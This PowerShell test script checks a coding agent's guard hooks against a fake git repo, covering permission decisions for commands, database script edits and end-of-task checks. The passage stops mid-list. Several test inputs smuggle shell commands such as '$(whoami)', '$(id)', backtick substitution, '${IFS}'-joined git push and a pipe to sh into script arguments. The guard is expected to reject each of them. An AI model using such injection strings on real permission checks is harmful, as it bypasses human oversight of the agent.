#requires -Version 7.0
# Direct tests of the kit's guard hooks. FAKE inputs only: no model, no network, and never the real repo.
#   pwsh -NoProfile -File .claude/hooks/tests/run-tests.ps1          (add -ShowAll to list passing cases too)
#   ... -Interp ps51   runs the hooks on Windows PowerShell 5.1 instead (from WSL, through Windows interop): the test
#                      repo goes in the Windows temp folder, and a test-only git.ps1 there runs WSL's git (no git.exe
#                      needed). The runner itself always runs on pwsh 7.
# Every hook is started the way settings.json starts it: through kit-run.ps1 with -ExecutionPolicy Bypass.
# Builds a throwaway git repo in the temp folder, pipes hook JSON into each script, prints pass/fail counts,
# deletes the repo. Exit code 0 = all pass. Cases live in cases.ps1; add one there when you change a rule.
#   ... -Match <text>  (v0.7.6) the quick loop while changing a guard rule: only the guard cases whose input or
#                      expected [kit] tag contains <text> (e.g. push, Designer, secret-search), plus the rule-table
#                      check. The full suite (kit-check) still runs before any commit.
param([switch]$ShowAll, [ValidateSet('pwsh', 'ps51')][string]$Interp = 'pwsh', [string]$Match = '')
$ErrorActionPreference = 'Stop'
$Hooks = Split-Path $PSScriptRoot -Parent
. (Join-Path $PSScriptRoot 'cases.ps1')
$KitRun = Join-Path $Hooks 'kit-run.ps1'
$Ps51 = '/mnt/c/Windows/System32/WindowsPowerShell/v1.0/powershell.exe'
$TempRoot = [IO.Path]::GetTempPath()
if ($Interp -eq 'ps51') {
    if (-not (Test-Path $Ps51)) { throw '-Interp ps51 needs WSL with Windows interop (powershell.exe was not found)' }
    $TempRoot = (& wslpath -u ((& $Ps51 -NoProfile -NonInteractive -Command '[IO.Path]::GetTempPath()') | Out-String).Trim()).Trim()
}
function ConvertTo-Win([string]$p) { return (& wslpath -w $p).Trim() }
# The -Command text settings.json gives each hook (checked against settings.json below, character for character).
# -Launch replaces the launcher path: the test repo has no kit-run.ps1, so the cases name the kit's own.
function Get-StartCommand([string]$Hook, [string]$Extra = '', [string]$Launch = '') {
    $l = if ($Launch) { "'$Launch'" } else { "([IO.Path]::Combine(`$env:CLAUDE_PROJECT_DIR, '.claude', 'hooks', 'kit-run.ps1'))" }
    $call = "& $l $Hook$(if ($Extra) { " $Extra" }); exit `$LASTEXITCODE"
    $c = switch ($Hook) {
        'session-start' { 'exit 0' }
        'stop-check'    { "[Console]::Error.WriteLine('[kit] stop-check-error: the kit launcher (.claude/hooks/kit-run.ps1) could not start, so the end-of-task check did not run. Tell the user; see .claude/docs/install.md.'); exit 1" }
        default         { "[Console]::Error.WriteLine('[kit] guard-error: the kit launcher (.claude/hooks/kit-run.ps1) could not start, so this action is blocked to keep the repo safe. Next: tell the user; the fix is in .claude/docs/install.md (Requirements). Do not retry or work around it.'); exit 2" }
    }
    return "try { $call } catch { $c }"
}
$KitRunIn = if ($Interp -eq 'ps51') { ConvertTo-Win $KitRun } else { $KitRun }
# One hook call, as settings.json makes it: powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command <text>.
# Returns the [kit] tag ('' = allowed, exitN = not a verdict), message, time. On ps51 the text is prefixed with the
# test-only PATH (git shim, fake dotnet) and LOCALAPPDATA.
# 'ask' = exit 0 with a PreToolUse "ask" decision on stdout whose reason is a [kit] line (16c). -Entry sets
# CLAUDE_CODE_ENTRYPOINT for the hook ('-' = unset); empty leaves the environment as it is.
$HookCall = {
    param([string]$Json, [string]$CmdText, [string]$Interp, [string]$Ps51, [string]$Entry = '')
    if ($Entry -eq '-') { $CmdText = "Remove-Item Env:CLAUDE_CODE_ENTRYPOINT -ErrorAction SilentlyContinue; $CmdText" }
    elseif ($Entry) { $CmdText = "`$env:CLAUDE_CODE_ENTRYPOINT = '$Entry'; $CmdText" }
    $sw = [Diagnostics.Stopwatch]::StartNew()
    if ($Interp -eq 'ps51') {
        $t = "`$env:PATH = `$env:KIT_PATH_ADD + [char]59 + `$env:PATH; if (`$env:KIT_TEST_LAD) { `$env:LOCALAPPDATA = `$env:KIT_TEST_LAD }; $CmdText"
        $all = $Json | & $Ps51 -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command $t 2>&1
    } else {
        $all = $Json | & pwsh -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command $CmdText 2>&1
    }
    $code = $LASTEXITCODE; $sw.Stop()
    $err = @($all | Where-Object { $_ -is [System.Management.Automation.ErrorRecord] })
    $out = (@($all | Where-Object { $_ -isnot [System.Management.Automation.ErrorRecord] }) | Out-String).Trim()
    $msg = ($err | Out-String).Trim()
    $got = if ($code -eq 0 -and $out -match '^\{"hookSpecificOutput":\{"hookEventName":"PreToolUse","permissionDecision":"ask","permissionDecisionReason":"\[kit\] [\w-]+: [^"\\]*"\}\}$') { $msg = $out; 'ask' }
           elseif ($code -eq 0 -and $out -ceq '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"allow","permissionDecisionReason":"[kit] read-only kit search script"}}') { $msg = $out; 'allow' }
           elseif ($code -eq 0) { if ($out) { $msg = $out; 'exit0-stdout' } else { '' } }
           elseif ($code -eq 2 -and $msg -match '^\[kit\] ([\w-]+):') { $Matches[1] } else { "exit$code" }
    return [pscustomobject]@{ Got = $got; Msg = $msg; Ms = $sw.ElapsedMilliseconds; Code = $code }
}

function New-TestRepo([string]$Dir) {
    New-Item -ItemType Directory -Force -Path $Dir | Out-Null
    Push-Location $Dir
    try {
        git init -q -b feature/x
        if ($LASTEXITCODE) { throw 'git init failed' }
        $files = @{
            '.claude/CLAUDE.md'                         = 'FAKE handbook'
            '.claude/docs/modules/testnote.md'          = "# FAKE note`n`nverified-at: abc1234 (FAKE date)."
            'Phoenix.EFCore/Gen.cs'                     = "// <auto-generated>`nFAKE"
            'Phoenix.EFCore/Hand.cs'                    = 'FAKE'
            'PhoenixRepository/Assets/DB/1_DBObjects.sql' = 'FAKE'
            'PhoenixRepository/Assets/DB/1_Café.sql'     = 'FAKE'
            'PhoenixWin/A.cs'                           = 'class A { }'
            'PhoenixWin/App.config'                     = '<configuration>FAKE</configuration>'   # K4h: like the real PhoenixWin
            'tools/q.ps1'                               = '$c = New-Object System.Data.SqlClient.SqlConnection "FAKE"'   # K4f: script-file cases
            'tools/up.py'                               = 'import requests'
            'tools/ok.ps1'                              = 'Write-Output hello'
        }
        foreach ($k in $files.Keys) { New-Item -ItemType Directory -Force -Path (Split-Path $k -Parent) | Out-Null; Set-Content -Path $k -Value $files[$k] }
        git add -A; git -c user.name=test -c user.email=test@test.invalid commit -qm init
        if ($LASTEXITCODE) { throw 'git commit failed' }
        # Untracked fakes, as in the first pass.
        New-Item -ItemType Directory -Force -Path '_guardtest' | Out-Null
        Set-Content -Path '_guardtest/Sample.cs' -Value 'class Sample { }'
        Set-Content -Path '_guardtest/appsettings.json' -Value '{ "Pwd": "GuardNeedle-FAKE-VALUE" }'
        # 16d: a git-ignored copy of a config file (as in bin/), for the folder-search rule.
        New-Item -ItemType Directory -Force -Path '_ignoredtest/bin' | Out-Null
        Set-Content -Path '_ignoredtest/Code.cs' -Value 'class C { }'
        Set-Content -Path '_ignoredtest/bin/appsettings.json' -Value '{ "Pwd": "GuardNeedle-FAKE-VALUE" }'
        Add-Content -Path '.git/info/exclude' -Value '_ignoredtest/bin/'
        # v0.8: a folder whose name looks like a C# file.
        New-Item -ItemType Directory -Force -Path '_codedir.cs' | Out-Null
        Set-Content -Path '_codedir.cs/appsettings.json' -Value '{ "Pwd": "GuardNeedle-FAKE-VALUE" }'
    } finally { Pop-Location }
}
# Branches are made when a case needs them. Git can't hold both Staging and Staging/x, so a clashing one is removed first.
function Switch-TestBranch([string]$Branch) {
    if ($Branch -eq 'DETACHED') { git -C $Proj checkout -q --detach 2>$null; if ($LASTEXITCODE) { throw 'detach failed' }; return }
    git -C $Proj rev-parse -q --verify "refs/heads/$Branch" *> $null
    if ($LASTEXITCODE) {
        git -C $Proj checkout -q feature/x 2>$null
        foreach ($b in @(git -C $Proj for-each-ref --format='%(refname:short)' refs/heads)) {
            if ($b -ne 'feature/x' -and ($Branch.StartsWith("$b/", 'OrdinalIgnoreCase') -or $b.StartsWith("$Branch/", 'OrdinalIgnoreCase') -or $b -ieq $Branch)) { git -C $Proj branch -q -D $b }
        }
        git -C $Proj branch -q $Branch feature/x; if ($LASTEXITCODE) { throw "git branch $Branch failed" }
    }
    git -C $Proj checkout -q $Branch 2>$null; if ($LASTEXITCODE) { throw "checkout $Branch failed" }
}
function Invoke-Hook([string]$Script, [hashtable]$Event, [string[]]$HookArgs = @()) {
    if ($Interp -eq 'ps51' -and $Event.cwd) { $Event = $Event.Clone(); $Event.cwd = ConvertTo-Win $Event.cwd }
    $json = $Event | ConvertTo-Json -Compress -Depth 8
    Push-Location $Proj
    try { return & $HookCall $json (Get-StartCommand ($Script -replace '\.ps1$', '') ($HookArgs -join ' ') $KitRunIn) $Interp $Ps51 } finally { Pop-Location }
}

$root = Join-Path $TempRoot ('kit-hook-tests-' + [guid]::NewGuid().ToString('N').Substring(0, 8))
$Proj = Join-Path $root 'repo'
$env:CLAUDE_PROJECT_DIR = $Proj
$savedWslEnv = $env:WSLENV; $savedPath = $env:PATH
# 16d: each run keeps the hooks' state (claude-kit-check/...) in its own temp folder, so two runs at once never share
# a session's state file. The hooks find it through [IO.Path]::GetTempPath(): TMPDIR on Linux, TMP/TEMP on Windows.
$StateRoot = Join-Path $root 'state'
$savedTmp = @{ TMPDIR = $env:TMPDIR; TMP = $env:TMP; TEMP = $env:TEMP }
# A dotnet stand-in on PATH, so the stop cases below see "dotnet found" unless a case takes it away (dotnet-missing).
# K4b: the cases never see a real dotnet. Off Windows, PATH drops every folder holding one (a login shell can add
# ~/.local/bin/dotnet); the other programs in such a folder (git, pwsh, ...) are linked from a test folder instead.
$FakeBin = Join-Path $root 'fakebin'
$NoDotnetPath = $savedPath
if ($Interp -ne 'ps51') {
    $ToolBin = Join-Path $root 'toolbin'; New-Item -ItemType Directory -Force $ToolBin | Out-Null
    $keep = foreach ($d in ($savedPath -split [IO.Path]::PathSeparator)) {
        if (-not $d) { continue }
        if (-not [IO.File]::Exists([IO.Path]::Combine($d, 'dotnet'))) { $d; continue }
        foreach ($f in [IO.Directory]::GetFiles($d)) {
            $to = Join-Path $ToolBin ([IO.Path]::GetFileName($f))
            if ([IO.Path]::GetFileName($f) -ne 'dotnet' -and -not (Test-Path $to)) { New-Item -ItemType SymbolicLink -Path $to -Target $f | Out-Null }
        }
    }
    $NoDotnetPath = (@($ToolBin) + @($keep)) -join [IO.Path]::PathSeparator
}
$FakeDotnet = Join-Path $FakeBin $(if ($Interp -eq 'ps51') { 'dotnet.exe' } else { 'dotnet' })
$rows = [System.Collections.Generic.List[object]]::new()
$counts = [ordered]@{}
$timing = $null
try {
    New-TestRepo $Proj
    New-Item -ItemType Directory -Force $FakeBin | Out-Null; Set-Content $FakeDotnet 'FAKE'
    if ($Interp -eq 'ps51') {
        $shim = Join-Path $root 'gitshim'; New-Item -ItemType Directory -Force $shim | Out-Null
        Set-Content (Join-Path $shim 'git.ps1') @'
# Test-only git for Windows PowerShell 5.1 on a host with no git.exe: runs WSL's git, with C:\ paths turned into /mnt/c/.
$a = foreach ($x in $args) { $s = [string]$x; if ($s -match '^([A-Za-z]):[\\/](.*)$') { '/mnt/' + $Matches[1].ToLower() + '/' + ($Matches[2] -replace '\\', '/') } else { $s } }
& wsl.exe -d $env:WSL_DISTRO_NAME -e git @a
exit $LASTEXITCODE
'@
        $env:KIT_PATH_ADD = $shim + ':' + $FakeBin            # /l in WSLENV: a Windows path list (shim;fakebin)
        $env:TMP = $StateRoot; $env:TEMP = $StateRoot          # /p in WSLENV: turned into the Windows path
        $env:WSLENV = "WSL_DISTRO_NAME:KIT_PATH_ADD/l:CLAUDE_PROJECT_DIR/p:KIT_TEST_LAD/p:TMP/p:TEMP/p:$savedWslEnv"
    } else {
        $env:PATH = "$FakeBin$([IO.Path]::PathSeparator)$NoDotnetPath"
        $env:TMPDIR = $StateRoot
    }
    New-Item -ItemType Directory -Force $StateRoot | Out-Null

    # ---- 1. Guard cases (old, new and 16c counted separately). They only read the repo, so each branch's cases run in parallel.
    $all = @(foreach ($c in $OldCases) { ,(@('old') + $c) }) + @(foreach ($c in $NewCases) { ,(@('new') + $c) }) + @(foreach ($c in $Cases16c) { ,(@('16c') + $c) }) + @(foreach ($c in $Cases16d) { ,(@('16d') + $c) })
    if ($Match) {   # v0.7.6: a case is [set, branch, script, tool, input, expected tag, ...]
        $all = @($all | Where-Object { (($_[4] | ConvertTo-Json -Compress -Depth 5) + ' ' + $_[5]).IndexOf($Match, [StringComparison]::OrdinalIgnoreCase) -ge 0 })
        if (-not $all) { throw "-Match '$Match' selects no guard case" }
    }
    foreach ($g in ($all | Group-Object { $_[1] })) {
        Switch-TestBranch $g.Name
        $evCwd = if ($Interp -eq 'ps51') { ConvertTo-Win $Proj } else { $Proj }
        $HookCallText = $HookCall.ToString()
        $StartCmds = @{ 'guard-paths' = (Get-StartCommand 'guard-paths' '' $KitRunIn); 'guard-commands' = (Get-StartCommand 'guard-commands' '' $KitRunIn) }
        $results = $g.Group | ForEach-Object -ThrottleLimit ([Environment]::ProcessorCount) -Parallel {
            $set, $branch, $script, $tool, $inp, $want, $mode, $entry = $_      # mode: $null = 'default', '-' = no field; entry: CLAUDE_CODE_ENTRYPOINT
            $ev = @{ session_id = 't'; hook_event_name = 'PreToolUse'; cwd = $using:evCwd; permission_mode = $(if ($mode) { $mode } else { 'default' }); tool_name = $tool; tool_input = $inp }
            if ($mode -eq '-') { $ev.Remove('permission_mode') }
            $json = $ev | ConvertTo-Json -Compress -Depth 8
            Set-Location $using:Proj
            $call = [scriptblock]::Create($using:HookCallText)
            $r = & $call $json ($using:StartCmds)[($script -replace '\.ps1$', '')] $using:Interp $using:Ps51 $(if ($entry) { $entry } else { 'cli' })
            $got = $r.Got; $msg = $r.Msg; $sw = [pscustomobject]@{ ElapsedMilliseconds = $r.Ms }
            $leak = $msg -match 'FAKE|select 1|GuardNeedle'                   # a message must never echo content or the command
            $ok = ($got -eq $want) -and -not $leak
            $what = if ($inp.command) { $inp.command } elseif ($inp.file_path) { $inp.file_path } elseif ($inp.notebook_path) { $inp.notebook_path } else { ($inp | ConvertTo-Json -Compress) }
            [pscustomobject]@{ ok = $(if ($ok) { 'PASS' } else { 'FAIL' }); set = $set; branch = $branch; tool = $tool; input = ($what -replace "`r?`n", '\n'); expected = $(if ($want) { $want } else { 'allow' }) + $(if ($mode -or $entry) { " [$(if ($mode) { $mode } else { 'default' })$(if ($entry) { ", $entry" })]" } else { '' }); actual = $(if ($got) { $got } else { 'allow' }); ms = $sw.ElapsedMilliseconds }
        }
        foreach ($r in $results) { $rows.Add($r) }
    }
    foreach ($set in @('old', 'new', '16c', '16d')) {
        $mine = @($rows | Where-Object set -eq $set)
        $counts["guard cases ($set)"] = "$(@($mine | Where-Object ok -eq 'PASS').Count) pass, $(@($mine | Where-Object ok -eq 'FAIL').Count) fail"
    }
    git -C $Proj checkout -q feature/x

    # v0.7.6: -Match stops here (its guard cases above, script headers below): the quick loop while changing a guard rule.
    if (-not $Match) {
    # ---- 2. (v0.2, 14 Dec) The per-command outcome check (kit-outcome.ps1) was retired: a kit change made through the
    # shell is reported by the end-of-task check (2c) instead. Its cases were removed with it.

    # Helpers kept from the retired outcome cases; the stop-check cases below use them.
    function Reset-TestRepo {
        git -C $Proj checkout -q -f feature/x 2>$null; git -C $Proj reset -q --hard; git -C $Proj clean -qfdx -- .claude eval
        git -C $Proj config --unset-all alias.p 2>$null; git -C $Proj config --unset-all push.default 2>$null
    }
    function Get-KitState {
        $items = foreach ($k in '.claude', 'eval') { $d = Join-Path $Proj $k; if (Test-Path $d) { Get-ChildItem $d -Recurse -File -Force | ForEach-Object { "$([IO.Path]::GetRelativePath($Proj, $_.FullName) -replace '\\', '/') $((Get-FileHash $_.FullName).Hash)" } } }
        return (@($items) | Sort-Object) -join "`n"
    }

    # ---- 2a. kit-script-allow (v0.2): the kit's read-only scripts run without a prompt by the relative or the absolute
    # in-repo path, from Bash or PowerShell; anything else on the line, another script, or another repo gets no allow.
    $pass = 0; $fail = 0
    $abs = (Join-Path $Proj '.claude/scripts') -replace '\\', '/'
    $allowCases = @(
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 FlatDiscountable'; W = 'allow' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 "next day" -In PhoenixWin/Views -Max 40'; W = 'allow' }
        @{ T = 'PowerShell'; C = 'pwsh -NoProfile -File .claude\scripts\phx-find.ps1 "next day"'; W = 'allow' }
        @{ T = 'Bash'; C = "pwsh -NoProfile -File $abs/sql-refs.ps1 -Name GetSchoolRate"; W = 'allow' }
        @{ T = 'PowerShell'; C = '& .claude/scripts/sql-refs.ps1 -Definition GetDiscountRate'; W = 'allow' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/pricing-copies.ps1 -Check'; W = 'allow' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/pricing-copies.ps1'; W = 'allow' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/pricing-copies.ps1 -Show SchoolPrice'; W = 'allow' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/pricing-copies.ps1 -Changed'; W = 'allow' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/pricing-copies.ps1 -Changed -Fix'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/pricing-copies.ps1 -Show VAT | head -80'; W = 'allow' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/pricing-copies.ps1 -Show "x y"'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/pricing-copies.ps1 -Show VAT -Check'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 $(whoami)'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 `whoami`'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File /tmp/other/.claude/scripts/phx-find.ps1 X'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/ps7-offer.ps1 -Decline'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/sql-refs.ps1 -Name "x y"'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/pricing-copies.ps1 -Fix'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -Command .claude/scripts/phx-find.ps1 X'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 X && git status'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 X > out.txt'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 GetSchoolRate 2>&1 | head -80'; W = 'allow' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/sql-refs.ps1 -Definition GetSchoolRate | head -n 120'; W = 'allow' }
        @{ T = 'PowerShell'; C = '& .claude/scripts/phx-find.ps1 X | Select-Object -First 40'; W = 'allow' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 X | tee out.txt'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 X | head -5 > out.txt'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 X | sh'; W = '' }
        # v0.3 (independent review, 14 Dec): a command hidden in the script PATH, cancelled out by '..', must not be allowed
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File "$(id)/../.claude/scripts/phx-find.ps1" X'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File $(id)/../.claude/scripts/phx-find.ps1 X'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File x;id;/../.claude/scripts/phx-find.ps1 X'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File x&&id&&/../.claude/scripts/phx-find.ps1 X'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File "`id`/../.claude/scripts/phx-find.ps1" X'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File "$(git${IFS}push${IFS}origin${IFS}main)/../.claude/scripts/phx-find.ps1" X'; W = '' }
        @{ T = 'PowerShell'; C = '& "$(Get-Process)/../.claude/scripts/phx-find.ps1" X'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File PhoenixWin/../.claude/scripts/phx-find.ps1 X'; W = '' }
        @{ T = 'Bash'; C = 'powershell -NoProfile -ExecutionPolicy Bypass -File .claude/scripts/phx-find.ps1 X'; W = 'allow' }
        @{ T = 'Bash'; C = "pwsh -NoProfile -File `"$abs/phx-find.ps1`" X"; W = 'allow' }
        # v0.8: several names in one call
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 GetSchoolRate DispatchID "next day"'; W = 'allow' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 A B C D E -Max 10 -In PhoenixWin'; W = 'allow' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 A B C D E F'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 A B $(whoami)'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 A B; whoami'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 A -Fix B'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/sql-refs.ps1 -Definition GetSchoolRate GetDiscountRate'; W = 'allow' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/sql-refs.ps1 -Name A B -Definition C'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/sql-refs.ps1 -Name A B > out.txt'; W = '' }
        # the quick path is not taken when an argument names something another rule looks for: that rule still decides
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 appsettings.json'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 X sqlcmd'; W = '' }
        @{ T = 'Bash'; C = 'pwsh -NoProfile -File .claude/scripts/phx-find.ps1 "git push origin main"'; W = '' }
    )
    foreach ($c in $allowCases) {
        $r = Invoke-Hook 'guard-commands.ps1' @{ session_id = 'test-session'; tool_use_id = 'toolu_allow'; cwd = $Proj; tool_name = $c.T; permission_mode = 'default'; tool_input = @{ command = $c.C } }
        $ok = ($c.W -eq 'allow' -and $r.Got -eq 'allow') -or ($c.W -eq '' -and $r.Got -ne 'allow')
        if ($ok) { $pass++ } else { $fail++; $rows.Add([pscustomobject]@{ ok = 'FAIL'; set = 'kit-script-allow'; branch = ''; tool = $c.T; input = $c.C; expected = $(if ($c.W) { $c.W } else { 'no allow' }); actual = "$($r.Got) $($r.Msg)" }) }
    }
    $counts['kit-script-allow'] = "$pass pass, $fail fail"

    # ---- 2b. v0.8: database scripts. A committed script is never edited. One that Claude created in this session can be;
    # any other uncommitted script asks first, and is blocked when nobody can be asked.
    $dbDir = 'PhoenixRepository/Assets/DB'
    function Test-ScriptEdit([string]$Name, [string]$Tool, [string]$File, [string]$Want, [string]$Sid = 'mine', [string]$Mode = 'default') {
        $r = Invoke-Hook 'guard-paths.ps1' @{ session_id = $Sid; cwd = $Proj; tool_name = $Tool; permission_mode = $Mode; tool_input = @{ file_path = "$dbDir/$File" } }
        if ($r.Got -eq $Want) { $script:sPass++ } else { $script:sFail++; $rows.Add([pscustomobject]@{ ok = 'FAIL'; set = 'database scripts'; branch = ''; tool = $Tool; input = "$Name ($File)"; expected = $(if ($Want) { $Want } else { 'allow' }); actual = "$($r.Got) $($r.Msg)" }) }
    }
    $script:sPass = 0; $script:sFail = 0
    $savedEntry = $env:CLAUDE_CODE_ENTRYPOINT; $env:CLAUDE_CODE_ENTRYPOINT = 'cli'
    Set-Content "$Proj/$dbDir/7_Theirs.sql" 'FAKE'
    Test-ScriptEdit 'uncommitted, not from this session: asks' 'Edit' '7_Theirs.sql' 'ask'
    Test-ScriptEdit 'the same when nobody can be asked: blocked' 'Edit' '7_Theirs.sql' 'released-script' 'mine' 'auto'
    Test-ScriptEdit 'overwriting it with Write: asks too' 'Write' '7_Theirs.sql' 'ask'
    Test-ScriptEdit 'a new script' 'Write' '6_Mine.sql' ''
    Set-Content "$Proj/$dbDir/6_Mine.sql" 'FAKE'
    Test-ScriptEdit 'edit it again in the same session' 'Edit' '6_Mine.sql' ''
    Test-ScriptEdit 'the same with nobody to ask' 'Edit' '6_Mine.sql' '' 'mine' 'auto'
    Test-ScriptEdit 'another session: asks' 'Edit' '6_Mine.sql' 'ask' 'other'
    git -C $Proj add "$dbDir/6_Mine.sql"
    Test-ScriptEdit 'staged, not committed' 'Edit' '6_Mine.sql' ''
    git -C $Proj -c user.name=t -c user.email=t@t.invalid commit -qm script
    Test-ScriptEdit 'committed: blocked, also in the session that wrote it' 'Edit' '6_Mine.sql' 'released-script'
    Add-Content "$Proj/$dbDir/6_Mine.sql" 'x'
    Test-ScriptEdit 'committed, then changed on disk: still blocked' 'Edit' '6_Mine.sql' 'released-script'
    git -C $Proj rm -q --cached "$dbDir/6_Mine.sql"
    Test-ScriptEdit 'committed, then untracked: still blocked' 'Edit' '6_Mine.sql' 'released-script'
    git -C $Proj reset -q --hard HEAD~1
    if ($Interp -eq 'ps51') { Test-ScriptEdit 'a released script by another spelling (Windows ignores case)' 'Edit' '1_dbobjects.SQL' 'released-script' }
    git -C $Proj branch -q -f Development; git -C $Proj checkout -q Development
    Test-ScriptEdit 'a new script on a protected branch: blocked ...' 'Write' '8_Blocked.sql' 'protected-branch'
    git -C $Proj checkout -q feature/x; Set-Content "$Proj/$dbDir/8_Blocked.sql" 'FAKE'
    Test-ScriptEdit '... and not remembered as created' 'Edit' '8_Blocked.sql' 'ask'
    Test-ScriptEdit 'an Edit of a script that is not there creates nothing ...' 'Edit' '9_Missing.sql' ''
    Set-Content "$Proj/$dbDir/9_Missing.sql" 'FAKE'
    Test-ScriptEdit '... so it is not remembered either' 'Edit' '9_Missing.sql' 'ask'
    Remove-Item "$Proj/$dbDir/7_Theirs.sql", "$Proj/$dbDir/8_Blocked.sql", "$Proj/$dbDir/9_Missing.sql"
    Remove-Item "$Proj/$dbDir/6_Mine.sql" -ErrorAction SilentlyContinue
    $env:CLAUDE_CODE_ENTRYPOINT = $savedEntry
    $counts['database scripts'] = "$script:sPass pass, $script:sFail fail"

    # ---- 2c. Stop check (stop-check.ps1): kit folders against HEAD when Claude finishes. Blocks once, names each file
    # with its undo, never changes a file, and running the printed undo (pwsh, and bash when present) restores HEAD.
    function Invoke-Stop([string]$Sid, [bool]$Active = $false) {
        Invoke-Hook 'stop-check.ps1' @{ session_id = $Sid; hook_event_name = 'Stop'; cwd = $Proj; stop_hook_active = $Active; transcript_path = '/x' }
    }
    function Get-StopState([string]$Sid) { Join-Path $StateRoot "claude-kit-check/$Sid/stop-check.txt" }
    # K1: the stop check compares against the snapshot session-start takes; each case starts a session first.
    function Start-Session([string]$Sid, [string]$Dir = $Proj) {
        $saved = $env:CLAUDE_PROJECT_DIR; $env:CLAUDE_PROJECT_DIR = $Dir
        try { return Invoke-Hook 'session-start' @{ session_id = $Sid; hook_event_name = 'SessionStart'; cwd = $Dir; source = 'startup' } } finally { $env:CLAUDE_PROJECT_DIR = $saved }
    }
    function Get-SnapPath([string]$Sid) { Join-Path $StateRoot "claude-kit-check/$Sid/snapshot.txt" }
    # The "ignored file only" case adds settings.local.json to .git/info/exclude; the by-name cases remove it first.
    function Clear-Exclude { (Get-Content "$Proj/.git/info/exclude") | Where-Object { $_ -ne '.claude/settings.local.json' } | Set-Content "$Proj/.git/info/exclude" }
    $stopCases = @(
        @{ Name = 'stop: clean kit folders';            Do = { };                                                              Want = '' }
        @{ Name = 'stop: change outside the kit only';  Do = { Add-Content "$Proj/PhoenixWin/A.cs" '// x' };                    Want = '' }
        @{ Name = 'stop: ignored file only';            Do = { Add-Content "$Proj/.git/info/exclude" '.claude/settings.local.json'; Set-Content "$Proj/.claude/settings.local.json" '{}' }; Want = '' }
        @{ Name = 'stop: settings.local.json, not ignored';  Do = { Clear-Exclude; Set-Content "$Proj/.claude/settings.local.json" '{}' };   Want = '' }
        @{ Name = 'stop: settings.local.json, staged';       Do = { Clear-Exclude; Set-Content "$Proj/.claude/settings.local.json" '{}'; git -C $Proj add .claude/settings.local.json }; Want = '' }
        @{ Name = 'stop: settings.local.json plus a kit change'; Do = { Clear-Exclude; Set-Content "$Proj/.claude/settings.local.json" '{}'; Add-Content "$Proj/.claude/CLAUDE.md" 'x' }; Want = 'stop-check'; NoUndo = $true
           Has = @("modified  .claude/CLAUDE.md  undo: git checkout HEAD -- '.claude/CLAUDE.md'"); Lacks = @('settings.local.json') }
        @{ Name = 'stop: settings.local.json in eval/ is listed'; Do = { Clear-Exclude; New-Item -ItemType Directory -Force "$Proj/eval" | Out-Null; Set-Content "$Proj/eval/settings.local.json" '{}' }; Want = 'stop-check'
           Has = @("new  eval/settings.local.json  undo: rm -- 'eval/settings.local.json'") }
